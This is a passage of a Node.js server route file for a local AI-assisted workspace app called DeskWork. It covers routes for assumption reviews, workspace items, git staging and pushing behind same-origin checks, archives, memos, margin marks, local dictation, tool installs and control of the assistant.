     its desk. The open endpoint is also the gate that keeps the tool honest: if the summoning did not
     ask for a review, it says so and no review exists to be shown. */
  if (method === "POST" && p === "/api/assumptions/open") {
    const id = await deskOf(url);
    const b = await readJsonBody(req).catch(() => ({}));
    if (!agent.wantsAssumptions(id)) return json(res, 200, { ok: false, off: true });
    let review;
    try {
      review = await store.openAssumptions(id, { items: b.items, kind: b.kind, turn: agent.turnOf(id) });
    } catch (e) {
      return json(res, e.status || 400, { error: e.message });
    }
    agent.noteAssumptions(id); // the ledger now waits on the human, and a knock is how they find out
    emit({ t: "assumptions", w: id, review });
    return json(res, 200, { ok: true, review });
  }
  if (method === "GET" && p === "/api/assumptions") {
    const id = await deskOf(url);
    return json(res, 200, { ok: true, ...(await store.getAssumptions(id)) });
  }
  let ar = m(/^\/api\/assumptions\/([\w.-]+)$/);
  if (ar && method === "GET") {
    const id = await deskOf(url);
    const { reviews } = await store.getAssumptions(id, { limit: 40 });
    const review = reviews.find((r) => r.id === ar[1]) || null;
    if (!review) return json(res, 404, { error: "no such review" });
    /* `answer` is the sentence the assistant is handed back, rendered here so the modal, the ledger
       and the tool result cannot drift apart into three phrasings of the same decision. */
    return json(res, 200, { ok: true, review, answer: review.status === "open" ? null : reviewAnswerText(review) });
  }
  if (method === "POST" && p === "/api/assumptions/answer") {
    const id = await deskOf(url);
    const b = await readJsonBody(req).catch(() => ({}));
    const review = await store.answerAssumptions(id, b.id, { items: b.items, dismissed: b.dismissed === true });
    if (!review) return json(res, 404, { error: "no such review" });
    agent.noteAssumptions(id); // nothing is waiting on it any more — the ledger says so from here
    emit({ t: "assumptions", w: id, review });
    return json(res, 200, { ok: true, review });
  }

  // ---- state snapshot (for load & reconnect) ----
  if (method === "GET" && p === "/api/state") {
    const id = await deskOf(url);
    const ws = (await store.list()).workspaces.find((w) => w.id === id);
    await store.sweepJunkPapers(id); // papers that were never papers go before they ship
    const m2 = await store.normalizeAgentOrder(id); // squares the assistant's pile once, per desk
    const eff = await store.effectiveSettings(id); // the two pad opt-ins start from the desk's answer
    return json(res, 200, {
      workspace: ws,
      items: m2.items,
      plan: await store.getPlan(id),
      agent: agent.snapshot(id),
      trace: await store.getTrace(id),
      shelf: await store.listShelf(id),
      // the hand-over: memos are appended at the end of a turn, touched files measured there
      memos: await store.getMemos(id),
      touched: await store.getTouched(id),
      // what this desk is waiting on right now (an answer, a note to read, a step back mid-task)
      attention: await store.attentionFor(id),
      /* Marginalia: counts, not the marks themselves. A card needs to know whether a pen is on it and
         the topbar needs a total; the sentences arrive per sheet when a sheet is opened. */
      markCounts: await store.markCounts(id),
      // what the pad's "mark your doubts" box starts life set to, for this desk: the same two layers
      // the model and the effort use, so the box is never showing one thing and the desk doing another
      markDoubts: eff.markDoubts === true,
      // …and the same for the pad's "check assumptions" box beside it
      reviewAssumptions: eff.reviewAssumptions === true,
      /* The assumption review this desk is waiting on, if any, plus the recent ones behind it: the
         modal paints from the open one and shows what the human already checked this turn. */
      assumptions: await store.getAssumptions(id),
      // this desk's packed-away work sessions, and whether the desk currently holds any —
      // the archive dialog and the ask-before-return flow both read their facts from here
      archives: { list: await store.listArchives(id), deskHasWork: await store.deskHasWork(id) },
    });
  }

  // ---- items ----
  if (method === "POST" && (p === "/api/items/note" || p === "/api/items/spec")) {
    const id = await deskOf(url);
    const { title, body, meta, kind: wantKind } = await readJsonBody(req);
    const kind = p.endsWith("spec") ? "spec" : wantKind === "voice" ? "voice" : "note";
    if (!body || !String(body).trim()) return json(res, 400, { error: "empty body" });
    const item = await store.writeTextItem(id, {
      kind,
      title: title || (kind === "spec" ? "spec" : `note-${new Date().toISOString().slice(5, 16).replace("T", "-")}`),
      body: String(body),
      meta: meta || null,
    });
    emit({ t: "item", phase: "add", item, w: id });
    return json(res, 200, item);
  }
  if (method === "POST" && p === "/api/items/upload") {
    const id = await deskOf(url);
    const { kind, files } = await readJsonBody(req);
    if (!["file", "image"].includes(kind) || !Array.isArray(files) || !files.length)
      return json(res, 400, { error: "kind must be file|image, files non-empty" });
    if (files.length > 4000) return json(res, 400, { error: "too many files" });
    const items = [];
    for (const f of files) {
      if (!f || !f.rel) continue;
      const buf = Buffer.from(f.data || "", "base64");
      if (buf.length > MAX_FILE) return json(res, 413, { error: `file too large: ${f.rel}` });
      const memberKind = /\.(png|jpe?g|gif|webp|svg|bmp|avif)$/i.test(f.rel) ? "image" : "file";
      const { subdir, targetRel } = await store.writeFileItem(id, { kind: memberKind, rel: f.rel, data: buf });
      const mime = f.mime || MIME[path.extname(targetRel).toLowerCase()] || null;
      items.push(await store.addItem(id, { kind: memberKind, title: path.basename(targetRel), relPath: `${subdir}/${targetRel}`, size: buf.length, mime }));
    }
    for (const item of items) emit({ t: "item", phase: "add", item, w: id });
    return json(res, 200, { items });
  }
  if (method === "POST" && p === "/api/items/folder") {
    // A folder joins the desk as a PATH REFERENCE (a symlink in desk/folders/),
    // never as a copy of its contents. The browser can't reveal absolute paths,
    // so the picker runs here, on the machine that owns the files.
    const id = await deskOf(url);
    let pth = String((await readJsonBody(req)).path || "").trim();
    if (!pth) {
      const picked = await pickFolder();
      if (picked.cancelled) return json(res, 200, {});
      if (picked.unavailable) return json(res, 422, { error: "couldn't open the folder picker here" });
      pth = picked.path || "";
      if (!pth) return json(res, 200, {});
    }
    if (pth === "~") pth = os.homedir();
    else if (pth.startsWith("~/")) pth = path.join(os.homedir(), pth.slice(2));
    if (!path.isAbsolute(pth)) return json(res, 400, { error: `not an absolute path: ${pth}` });
    pth = path.resolve(pth);
    const st = await stat(pth).catch(() => null);
    if (!st) return json(res, 404, { error: `no folder at ${pth}` });
    if (!st.isDirectory()) return json(res, 400, { error: `not a folder: ${pth}` });
    const item = await store.addFolderRef(id, pth);
    emit({ t: "item", phase: "add", item, w: id });
    return json(res, 200, item);
  }
  mm = m(/^\/api\/items\/([0-9a-f]+)$/);
  if (mm && method === "PUT") {
    const id = await deskOf(url);
    const item = await store.findItem(id, mm[1]);
    if (!item) return json(res, 404, { error: "not found" });
    const { title, body } = await readJsonBody(req);
    let out = item;
    if (body !== undefined && ["spec", "note", "voice", "artifact"].includes(item.kind)) {
      const abs = path.join(store.wsDir(id), item.path);
      await stat(abs).catch(() => {
        throw Object.assign(new Error("sheet vanished"), { status: 410 });
      });
      await writeFile(abs, String(body), "utf8");
      out = await store.updateItem(id, item.id, { title: title || undefined, meta: { editedAt: Date.now() } });
      out = (await store.manifest(id)).items.find((x) => x.id === item.id) || out;
      out.size = Buffer.byteLength(String(body));
      emit({ t: "item", phase: "update", item: out, w: id });
    } else if (title) {
      out = await store.updateItem(id, item.id, { title });
      emit({ t: "item", phase: "update", item: out, w: id });
    }
    return json(res, 200, out);
  }
  if (mm && method === "DELETE") {
    // taking a sheet off the desk is never destruction — it goes to the shelf
    const id = await deskOf(url);
    const r = await store.shelfItems(id, [mm[1]]);
    if (!r.shelved.length) return json(res, 404, { error: "not found" });
    for (const it of r.shelved) emit({ t: "item", phase: "remove", item: it, w: id });
    await emitShelf(id);
    return json(res, 200, { ok: true, shelved: r.shelved[0].id });
  }
  mm = m(/^\/api\/items\/([0-9a-f]+)\/content$/);
  if (mm && method === "GET") {
    const id = await deskOf(url);
    const item = await store.findItem(id, mm[1]);
    if (!item) return json(res, 404, { error: "not found" });
    return json(res, 200, { item, content: await store.itemContent(id, item) });
  }
  mm = m(/^\/api\/items\/([0-9a-f]+)\/raw$/);
  if (mm && method === "GET") {
    const id = await deskOf(url);
    const item = await store.findItem(id, mm[1]);
    if (!item) return json(res, 404, { error: "not found" });
    const buf = await store.readRaw(id, item);
    /* Assistant paper is registered without a mime, so the extension carries it — otherwise a
       screenshot the viewer just decided to draw would arrive labelled a download. */
    const type = item.mime || imageMime(item.path) || MIME[path.extname(item.path).toLowerCase()] || "application/octet-stream";
    res.writeHead(200, { "content-type": type, "content-length": buf.length, "cache-control": "no-store" });
    return res.end(buf);
  }
  mm = m(/^\/api\/items\/([0-9a-f]+)\/open$/);
  if (mm && method === "POST") {
    // hand the sheet to the OS so it opens in the default app for its extension
    const id = await deskOf(url);
    const item = await store.findItem(id, mm[1]);
    if (!item) return json(res, 404, { error: "not found" });
    const abs = path.join(store.wsDir(id), item.path);
    try { await stat(abs); } catch { return json(res, 410, { error: "the sheet is no longer on disk" }); }
    try { await openWith(abs); }
    catch (e) {
      console.error("[deskwork] open failed:", e.message);
      return json(res, 502, { error: e.message.slice(0, 300) });
    }
    return json(res, 200, { ok: true });
  }
  mm = m(/^\/api\/items\/([0-9a-f]+)\/terminal$/);
  if (mm && method === "POST") {
    /* Open a terminal at the folder the sheet points at — meta.ref, the real target, not the
       symlink inside the desk folder (that is where the work happens; ↗ resolves the same way).
       The route accepts only an item id, never a caller-supplied path — no traversal surface —
       and still asserts the sheet sits inside the desk before following the reference. */
    const id = await deskOf(url);
    const item = await store.findItem(id, mm[1]);
    if (item && item.kind !== "folder") return json(res, 404, { error: "only folder sheets open terminals" });
    let target;
    try { ({ target } = await folderTarget(id, item)); }
    catch (e) { return json(res, e.status || 410, { error: String(e.message || e).slice(0, 300) }); }
    try { await openTerminal(target); }
    catch (e) {
      console.error("[deskwork] terminal failed:", e.message);
      return json(res, 502, { error: String(e.message || e).slice(0, 300) });
    }
    return json(res, 200, { ok: true, dir: target });
  }
  /* ---- what changed in a linked folder (read-only: see server/git.js for the whole contract) ----
     Three routes, all addressed by item id and never by a path. `git` is the cheap one the cards ask
     after the desk has painted; `git/peek` is the panel opening; `git/diff` is one file of it, with
     the path taken from what git itself listed. Not-a-repo is a 200 answer, because for the great
     majority of folders on the desk that is the truth and not a failure. */
  /* What the push button would do, without doing it. The panel needs the destination to word its
     confirmation before the human commits to the click, and that sentence must come from the server,
     so it cannot name a branch the push would not land on. peek carries it: the panel is already
     asking, and a second round trip to open a dialog is one too many. */
  mm = m(/^\/api\/items\/([0-9a-f]+)\/(git|git\/peek|git\/diff)$/);
  if (mm && method === "GET") {
    const route = mm[2];
    const id = await deskOf(url);
    const item = await store.findItem(id, mm[1]);
    if (item && item.kind !== "folder") return json(res, 404, { error: "only folder sheets have a git state" });
    let dir, target;
    try { ({ dir, target } = await folderTarget(id, item)); }
    catch (e) { return json(res, e.status || 410, { error: String(e.message || e).slice(0, 300) }); }
    const fresh = url.searchParams.get("fresh") === "1";
    try {
      if (route === "git") {
        const g = await gitlib.probe(target, dir);
        return json(res, 200, g);
      }
      if (route === "git/peek") {
        const g = await gitlib.peek(target, dir, { fresh });
        return json(res, 200, g);
      } const want = url.searchParams.get("file");
      if (!want) return json(res, 400, { error: "say which file to diff" });
      const d = await gitlib.fileDiff(target, dir, want, { ws: url.searchParams.get("ignorews") === "1" });
      const status = d.kind === "unknown" || d.kind === "refused" ? 400 : d.kind === "error" ? 502 : 200;
      return json(res, status, d);
    } catch (e) {
      console.error(`[deskwork] ${route} failed for “${item.title}”:`, e.message);
      return json(res, 500, { error: String(e.message || e).slice(0, 300) });
    }
  }
  /* ---- staging, committing, pushing: the Δ panel, now with a write ----
     Three POST routes, addressed by item id and never by a path, exactly like the three reads above
     them. They are the only doors into git.js's write surface, and each one is a human who clicked a
     button: no agent turn, no probe, no page load composes these calls.
     A browser sends a cross-origin POST without asking permission whenever the body is a "simple"
     content-type — and the desk has no login, because it is a loopback desk. So these three check
     where the request claims to come from before they let it near an index: same origin or nothing.
     (curl and the probes send no Origin at all, which stays allowed.) */
  mm = m(/^\/api\/items\/([0-9a-f]+)\/git\/(stage|commit|push)$/);
  if (mm && method === "POST") {
    if (!sameOrigin(req)) return json(res, 403, { error: "DeskWork only writes to a repo when its own desk asks it to" });
    const action = mm[2];
    const id = await deskOf(url);
    const item = await store.findItem(id, mm[1]);
    if (item && item.kind !== "folder") return json(res, 404, { error: "only folder sheets have a git state" });
    let dir, target;
    try { ({ dir, target } = await folderTarget(id, item)); }
    catch (e) { return json(res, e.status || 410, { error: String(e.message || e).slice(0, 300) }); }
    const body = await readJsonBody(req);
    let out;
    try {
      if (action === "stage") out = await gitlib.stage(target, dir, { paths: Array.isArray(body.paths) ? body.paths : [], staged: body.staged !== false });
      else if (action === "commit") out = await gitlib.commit(target, dir, { message: body.message });
      else out = await gitlib.push(target, dir);
    } catch (e) {
      console.error(`[deskwork] git ${action} failed for “${item.title}”:`, e.message);
      return json(res, e.status || 500, { error: String(e.message || e).slice(0, 300) });
    }
    if (!out?.ok) return json(res, out?.status || 502, { error: out?.error || `git ${action} failed` });
    console.log(`[deskwork] git ${action} · ${item.title} · ${out.files ?? out.head?.sha ?? `${out.remote}/${out.branch}`}`);
    /* Every tab looking at this desk gets the same nudge it gets when a turn ends: the count on the
       card and the list in the panel are re-asked, rather than being patched from what this tab hoped
       the button did. The repo's answer is always the one that repaints. */
    emit({ t: "git", phase: "changed", id, w: id });
    return json(res, 200, out);
  }
  if (method === "POST" && p === "/api/items/clear") {
    // take a whole stack, the whole surface (stack: null), or an exact list of sheets
    const id = await deskOf(url);
    const body = await readJsonBody(req);
    let shelved = [];
    let memos = [];
    if ("stack" in body) {
      if (body.stack != null && !STACKS.includes(body.stack))
        return json(res, 400, { error: `stack must be one of ${STACKS.join(", ")} or null` });
      ({ shelved, memos } = await store.shelfStack(id, body.stack ?? null));
    } else if (Array.isArray(body.ids) && body.ids.length) {
      if (body.ids.length > 600) return json(res, 400, { error: "too many ids" });
      ({ shelved } = await store.shelfItems(id, body.ids.map(String)));
    } else {
      // an ambiguous request must never mean "clear everything"
      return json(res, 400, { error: "say which sheets: stack (or null for the whole desk), or ids" });
    }
    for (const it of shelved) emit({ t: "item", phase: "remove", item: it, w: id });
    for (const memo of memos) emit({ t: "memo", phase: "remove", memo, w: id });
    await emitShelf(id);
    if (memos.length) await agent.touchMemos(id); // putting a memo away counts as seeing it
    // the memo shelf ids ride back so the tab that pressed "clear" can undo the turn cards too
    return json(res, 200, { ok: true, shelved: shelved.length, memos: memos.map((x) => store.memoShelfId(x.turn)) });
  }
  if (method === "POST" && p === "/api/items/reorder") {
    const id = await deskOf(url);
    const { stack, ids } = await readJsonBody(req);
    await store.reorder(id, stack, ids);
    emit({ t: "item", phase: "reorder", w: id });
    return json(res, 200, { ok: true });
  }

  // ---- the shelf ----
  if (method === "GET" && p === "/api/shelf/leftovers") {
    // what a sweep would delete — two small trees, read live so the confirm dialog can name
    // every file before anything is destroyed
    const id = await deskOf(url);
    return json(res, 200, await store.leftovers(id));
  }
  mm = m(/^\/api\/shelf\/(restore|throw|empty)$/);
  if (mm && method === "POST") {
    const id = await deskOf(url);
    const [, act] = mm;
    const body = await readJsonBody(req).catch(() => ({}));
    if (act === "restore") {
      // ids starting with memo- are memos put away with their turn, not sheets
      const r = body.all
        ? await store.unshelveAll(id)
        : await store.unshelve(id, String(body.id || ""));
      const items = r.items || (r.item ? [r.item] : []);
      const memos = r.memos || (r.memo ? [r.memo] : []);
      if (!items.length && !memos.length) return json(res, 404, { error: "nothing on the shelf to put back" });
      for (const it of items) emit({ t: "item", phase: "add", item: it, w: id });
      for (const memo of memos) emit({ t: "memo", phase: "update", memo, w: id });
      await emitShelf(id);
      if (memos.length) await agent.touchMemos(id); // a memo back on the desk is paper that may be unread
      return json(res, 200, { ok: true, items, memos });
    }
    if (act === "throw") {
      const r = await store.throwAway(id, String(body.id || ""));
      if (!r.thrown) return json(res, 404, { error: "not on the shelf" });
      await emitShelf(id);
      return json(res, 200, { ok: true });
    }
    // "empty for good" destroys the shelf and, with sweep, the desk's paper folders that hold
    // files which never became sheets (only inside findings/ + output/, symlink-safe)
    const r = await store.emptyShelf(id, { sweep: body.sweep === true });
    await emitShelf(id);
    if (r.swept.length) {
      await store.appendTrace(id, { t: "status", ts: Date.now(), text: `emptied the shelf — ${r.cleared} sheet(s) destroyed, ${r.swept.length} leftover file(s) swept from the desk's paper folders` });
    }
    return json(res, 200, { ok: true, cleared: r.cleared, swept: r.swept });
  }

  /* ---- archiving a desk's work ----------------------------------------------------
     The whole desk folder is packed into archive/ and cleared for a fresh session; folder
     references stay on the desk. The list is per desk — a session belongs to the desk that
     worked it. All three writes stop the desk's assistant and side chat first: a live pi
     process holds its session open and could mint papers into a folder being cleared.
     Like the git writes, they check where the request came from — a page other than the
     desk's own does not get to clear a desk, however politely it asks. */
  if (method === "GET" && p === "/api/archives") {
    const id = await deskOf(url);
    return json(res, 200, {
      archives: await store.listArchives(id),
      deskHasWork: await store.deskHasWork(id),
      defaultName: await store.defaultArchiveName(id),
    });
  }
  if (method === "POST" && p === "/api/archives") {
    if (!sameOrigin(req)) return json(res, 403, { error: "DeskWork only archives a desk when its own page asks" });
    const id = await deskOf(url);
    const { name } = await readJsonBody(req).catch(() => ({}));
    agent.stop(id);
    chat.stop(id);
    agent.resetSessionCache(id); // the last reply was packed away — the bubble must not outlive it
    const entry = await store.archiveDesk(id, name);
    emit({ t: "archive", phase: "archived", w: id, archive: entry });
    console.log(`[deskwork] archived “${entry.name}” at ${id} — ${entry.sheets} sheet(s), ${entry.memos} memo(s), ${(entry.size / 1048576).toFixed(1)} MB; the desk starts fresh`);
    return json(res, 200, { ok: true, archive: entry });
  }
  mm = m(/^\/api\/archives\/([0-9a-f]+)\/restore$/);
  if (mm && method === "POST") {
    if (!sameOrigin(req)) return json(res, 403, { error: "DeskWork only swaps a desk's session when its own page asks" });
    const id = await deskOf(url);
    const body = await readJsonBody(req).catch(() => ({}));
    const archiveFirst = body.archive && typeof body.archive === "object" ? { name: body.archive.name } : null;
    agent.stop(id);
    chat.stop(id);
    agent.resetSessionCache(id); // the desk's memory was swapped: nothing cached survives the swap
    const r = await store.restoreDesk(id, mm[1], archiveFirst, body.discard === true);
    emit({ t: "archive", phase: "restored", w: id, archive: r.restored });
    console.log(`[deskwork] returned ${id} to “${r.restored.name}”${r.archived ? ` — the work before it is archived as “${r.archived.name}”` : ""}`);
    return json(res, 200, r);
  }
  mm = m(/^\/api\/archives\/([0-9a-f]+)$/);
  if (mm && method === "DELETE") {
    if (!sameOrigin(req)) return json(res, 403, { error: "DeskWork only deletes an archive when its own page asks" });
    const id = await deskOf(url);
    await store.deleteArchive(id, mm[1]);
    emit({ t: "archive", phase: "deleted", w: id });
    return json(res, 200, { ok: true });
  }

  // ---- memos: the hand-over notes one per finished turn ----
  if (method === "GET" && p === "/api/memos") {
    const id = await deskOf(url);
    return json(res, 200, { memos: await store.getMemos(id), touched: await store.getTouched(id) });
  }
  if (method === "POST" && p === "/api/memo/read") {
    // reading the memo is what clears the dot — the assistant's word for "I've seen this"
    const id = await deskOf(url);
    const body = await readJsonBody(req).catch(() => ({}));
    const turn = Number(body.turn);
    if (!Number.isFinite(turn)) return json(res, 400, { error: "turn must be a number" });
    const memo = await store.markMemoRead(id, turn);
    if (!memo) return json(res, 404, { error: "no memo for that turn" });
    emit({ t: "memo", phase: "update", memo, w: id });
    await agent.touchMemos(id); // read: this desk may want nothing from you now
    return json(res, 200, { ok: true, memo });
  }

  /* The Out-Tray's "mark all read": one desk, or every desk with {all:true} — the tray offers both. Two
     kinds of row move, each into the state the desk already has a word for: a memo stops being unread, and a
     mark is `seen` — the margin's own folded-away state, which is why the tray needs no second source of
     truth about what waits. The closing line is the DESK's, not the human's, so no answer is invented and my
     brief stays honest. A held question never moves: that wants an answer, not a click. Each desk gets its
     own frames and its ledger recomputed, which is what puts the switcher dot and the waiting-banner away. */
  if (method === "POST" && p === "/api/tray/read-all") {
    const body = await readJsonBody(req).catch(() => ({}));
    // every desk call carries ?ws= from this tab; the tray's buttons name the desk they mean in the body,
    // because the head-line button means *every* desk and a foreign desk's row means that one, not this tab's
    let ids;
    const reg = await store.loadRegistry(); // loaded here so wsDir below can answer for a desk by name
    if (body && body.all === true) ids = reg.workspaces.map((w) => w.id);
    else if (body && typeof body.ws === "string" && body.ws) {
      ids = [String(body.ws)];
      store.wsDir(ids[0]); // 404 for a desk that is not in the registry
    } else ids = [await deskOf(url)];
    const swept = {};
    let memos = 0;
    let marks = 0;
    for (const id of ids) {
      const movedMemos = await sweepOrSkip(id, (x) => store.markAllMemosRead(x));
      const movedMarks = await sweepMarksOrSkip(id, (x) => store.settleAllWaitingMarks(x));
      if (!movedMemos.length && !movedMarks.length) continue;
      swept[id] = { memos: movedMemos.map((x) => x.turn), marks: movedMarks.map((x) => x.id) };
      memos += swept[id].memos.length;
      marks += swept[id].marks.length;
      emit({ t: "tray-read", w: id, phase: "read", memos: swept[id].memos, marks: swept[id].marks });
    }
    return json(res, 200, { ok: true, swept, memos, marks });
  }

  /* The undo of that sweep: { swept: { wsId: { memos: [turn…], marks: [id…] } } } puts back exactly what
     this button took — the memo dots, and the marks it set to `seen` (which it reopens only if the desk's own
     sweep was what closed them). */
  if (method === "POST" && p === "/api/tray/unread") {
    const body = await readJsonBody(req).catch(() => ({}));
    const byWs = body && typeof body.swept === "object" && body.swept ? body.swept : {};
    await store.loadRegistry(); // so a desk named in the map is looked up by name, not guessed at
    const restored = {};
    let memos = 0;
    let marks = 0;
    for (const [id, part] of Object.entries(byWs)) {
      const turns = part && Array.isArray(part.memos) ? part.memos : [];
      const ids = part && Array.isArray(part.marks) ? part.marks : [];
      const movedMemos = await sweepOrSkip(id, (x) => store.markMemosUnread(x, turns));
      const movedMarks = await sweepMarksOrSkip(id, (x) => store.reopenMarksSetByTray(x, ids));
      if (!movedMemos.length && !movedMarks.length) continue;
      restored[id] = { memos: movedMemos.map((x) => x.turn), marks: movedMarks.map((x) => x.id) };
      memos += restored[id].memos.length;
      marks += restored[id].marks.length;
      emit({ t: "tray-read", w: id, phase: "unread", memos: restored[id].memos, marks: restored[id].marks });
    }
    return json(res, 200, { ok: true, swept: restored, memos, marks });
  }

  if (method === "POST" && p === "/api/memo/shelve") {
    // "put this turn away" takes the memo with its papers — a memo left alone on a bare desk is
    // a receipt for a shipment nobody ordered, and the shelf is where paper waits
    const id = await deskOf(url);
    const body = await readJsonBody(req).catch(() => ({}));
    const turn = Number(body.turn);
    if (!Number.isFinite(turn)) return json(res, 400, { error: "turn must be a number" });
    const memo = await store.getMemo(id, turn);
    if (!memo) return json(res, 404, { error: "no memo for that turn" });
    let shelved = [];
    if (body.sheets !== false) {
      // only the sheets this turn produced — never anything the human placed
      shelved = (await store.shelfItems(id, (memo.sheets || []).map((s) => s.id))).shelved;
    }
    const { shelved: memosMoved } = await store.shelveMemos(id, [turn]);
    if (!memosMoved.length) {
      if (shelved.length) await emitShelf(id); // the papers went, the memo was already away
      return json(res, 409, { error: "that memo is already off the desk" });
    }
    for (const it of shelved) emit({ t: "item", phase: "remove", item: it, w: id });
    emit({ t: "memo", phase: "remove", memo: memosMoved[0], w: id });
    await emitShelf(id);
    await agent.touchMemos(id);
    return json(res, 200, { ok: true, shelved: [...shelved.map((s) => s.id), store.memoShelfId(turn)] });
  }

  // ---- Marginalia: marks on the paper, kept in the desk's margin ----
  /* A mark is the human's sentence about one span of one sheet. The margin is the desk's, never the
     document's, so these routes are the only door and the paper stays a plain file the assistant may
     rewrite. Marking is not summoning: nothing here seats anyone or sends a word to pi. */
  if (method === "GET" && p === "/api/marks") {
    const id = await deskOf(url);
    const sheetId = url.searchParams.get("sheet") || null;
    return json(res, 200, {
      marks: await store.getMarks(id, { sheetId, shelved: url.searchParams.get("shelved") === "1" }),
      counts: await store.markCounts(id),
    });
  }

  if (method === "POST" && p === "/api/marks/add") {
    const id = await deskOf(url);
    const body = await readJsonBody(req).catch(() => ({}));
    if (!body?.sheetId) return json(res, 400, { error: "a mark names the sheet it lies beside" });
    let mark;
    try {
      mark = await store.addMark(id, {
        sheetId: String(body.sheetId),
        kind: body.kind ? String(body.kind) : "query",
        author: body.author === "agent" ? "agent" : "human",
        body: body.body,
        anchor: body.anchor && typeof body.anchor === "object" ? body.anchor : {},
      });
    } catch (e) {
      return json(res, e.status || 500, { error: e.message });
    }
    emit({ t: "marks", w: id, sheetId: mark.sheetId, phase: "add", mark });
    await store.appendTrace(id, { t: "status", ts: Date.now(), text: `${mark.kind} mark on ${mark.sheet}: ${String(mark.body).slice(0, 90)}` });
    return json(res, 201, { mark });
  }

  if (method === "POST" && p === "/api/marks/edit") {
    const id = await deskOf(url);
    const body = await readJsonBody(req).catch(() => ({}));
    if (!body?.id) return json(res, 400, { error: "expected { id, body }" });
    let mark;
    try {
      mark = await store.editMark(id, String(body.id), { body: body.body, author: body.author === "agent" ? "agent" : "human" });
    } catch (e) {
      return json(res, e.status || 500, { error: e.message });
    }
    emit({ t: "marks", w: id, sheetId: mark.sheetId, phase: "edit", mark });
    return json(res, 200, { ok: true, mark });
  }

  /* Closing a mark. `answered` and `declined` both carry their words in the same call, because the
     line the spec makes the assistant pay is exactly the line this route refuses to accept empty. */
  if (method === "POST" && p === "/api/marks/status") {
    const id = await deskOf(url);
    const body = await readJsonBody(req).catch(() => ({}));
    if (!body?.id || !body.status) return json(res, 400, { error: "expected { id, status, note? }" });
    let mark;
    try {
      mark = await store.setMarkStatus(id, String(body.id), {
        status: String(body.status),
        note: body.note,
        author: body.author === "agent" ? "agent" : "human",
        turn: Number.isFinite(Number(body.turn)) ? Number(body.turn) : null,
      });
    } catch (e) {
      return json(res, e.status || 500, { error: e.message });
    }
    emit({ t: "marks", w: id, sheetId: mark.sheetId, phase: "status", mark });
    await store.appendTrace(id, { t: "status", ts: Date.now(), text: `mark ${mark.status}: ${String(mark.resolution?.note || mark.body).slice(0, 90)}` });
    await agent.touchMemos(id); // a desk waiting on an answer may be waiting on less now
    return json(res, 200, { ok: true, mark });
  }

  if (method === "POST" && p === "/api/marks/delete") {
    // taking a mark off is the human's hand on the desk, same as taking a sheet off — and unlike a
    // sheet a mark has no shelf: the sentence was the whole of it
    const id = await deskOf(url);
    const body = await readJsonBody(req).catch(() => ({}));
    if (!body?.id) return json(res, 400, { error: "expected { id }" });
    const found = (await store.getMarks(id, { shelved: true })).find((x) => x.id === String(body.id)) || null;
    const r = await store.removeMark(id, String(body.id));
    if (!r.thrown) return json(res, 404, { error: "no such mark" });
    emit({ t: "marks", w: id, sheetId: found?.sheetId || null, phase: "remove", mark: found });
    return json(res, 200, { ok: true });
  }

  /* The Out-Tray: every desk, and on each one what is owed to the human. Oldest first everywhere —
     what has waited longest is what you most nearly missed. Uncommitted folders are not here: the
     desk already asks git about those after it paints, and the tray merges that live answer rather
     than caching a stale one. */
  if (method === "GET" && p === "/api/tray") {
    const desks = await store.tray();
    // the number the badge shows is the number the list contains, computed here from the same rows, so
    // the button and the tray it opens can never disagree
    return json(res, 200, { desks, count: desks.reduce((n, d) => n + d.rows.length, 0) });
  }

  // ---- the dictation flight recorder ----
  if (p === "/api/voice-log") {
    if (method === "POST") {
      const body = await readJsonBody(req);
      if (!body || !Array.isArray(body.lines)) return json(res, 400, { error: "expected { lines: [] }" });
      const file = await appendVoiceLog({ ...body, desk: url.searchParams.get("ws") || body.desk || "" });
      return json(res, 200, { ok: true, file });
    }
    if (method === "GET") return json(res, 200, { text: await voiceLogText(url.searchParams.get("n")) });
  }

  // ---- local dictation: whisper.cpp on this machine ----
  // The page records 16 kHz mono WAV and hands it over as the body; whisper runs here.
  // GET says what is installed, POST transcribes, POST /install bootstraps the binary.
  if (p === "/api/asr") {
    if (method === "GET") return json(res, 200, await asr.status());
    if (method === "POST") {
      const raw = await readBody(req);
      const lang = url.searchParams.get("lang") || "en";
      try {
        const r = await asr.transcribe(raw, { lang });
        return json(res, 200, r);
      } catch (e) {
        return json(res, e.status || 500, { error: String(e.message || e), status: await asr.status().catch(() => null) });
      }
    }
  }
  if (p === "/api/asr/install" && method === "POST") {
    const r = await asr.install();
    return json(res, 202, { ...r, status: await asr.status() });
  }

  // ---- the toolchains on this machine (whisper.cpp, dev-browser): what is installed, what is not ----
  // Read: every row at once, so the Settings panel is one request. Write: start one install, which
  // answers at once and reports through the row's `install` block afterwards. Both the human's click
  // in Settings and the assistant's own "I need a browser" call arrive here, so an install is always
  // visible in the panel and always ends up in the server terminal.
  if (p === "/api/tools" && method === "GET") {
    return json(res, 200, await tools.rows());
  }
  if (p === "/api/tools/install" && method === "POST") {
    const b = await readJsonBody(req).catch(() => ({}));
    let r;
    try { r = await tools.install(b.id, { force: b.force === true, chrome: b.chrome === true, cliOnly: b.cliOnly === true, daemon: b.daemon === true, grant: b.grant === true }); }
    catch (e) { return json(res, e.status || 500, { error: String(e.message || e) }); }
    return json(res, 202, { ...r, tools: (await tools.rows()).tools });
  }

  // ---- agent ----
  if (method === "POST" && p === "/api/agent/summon") {
    const body = await readJsonBody(req).catch(() => ({}));
    /* `markDoubts` and `reviewAssumptions` are the pad's two tick boxes: true or false is this
       summoning's answer, absent means "whatever the desk and the global default agreed". They travel
       with the ask, not with the process, because the clause is about this piece of work and not
       about who is sitting down. */
    const md = body.markDoubts === true ? true : body.markDoubts === false ? false : null;
    const ra = body.reviewAssumptions === true ? true : body.reviewAssumptions === false ? false : null;
    await agent.summon(await deskOf(url), body.instructions || "", { markDoubts: md, reviewAssumptions: ra });
    return json(res, 200, { ok: true });
  }
  if (method === "POST" && p === "/api/agent/message") {
    const { text } = await readJsonBody(req);
    if (!text || !text.trim()) return json(res, 400, { error: "empty" });
    await agent.message(await deskOf(url), String(text).trim());
    return json(res, 200, { ok: true });
  }
  if (method === "POST" && p === "/api/agent/answer") {
    const { id, value, cancelled } = await readJsonBody(req);
    const ok = agent.answer(await deskOf(url), { id, value, cancelled });
    return json(res, ok ? 200 : 404, { ok });
  }
  if (method === "POST" && p === "/api/agent/abort") {
    agent.abort(await deskOf(url));
    return json(res, 200, { ok: true });
  }
  if (method === "POST" && p === "/api/agent/stop") {
    agent.stop(await deskOf(url)); // emits its own agent-off event
    return json(res, 200, { ok: true });
  }
  if (method === "POST" && p === "/api/agent/clear-traces") {
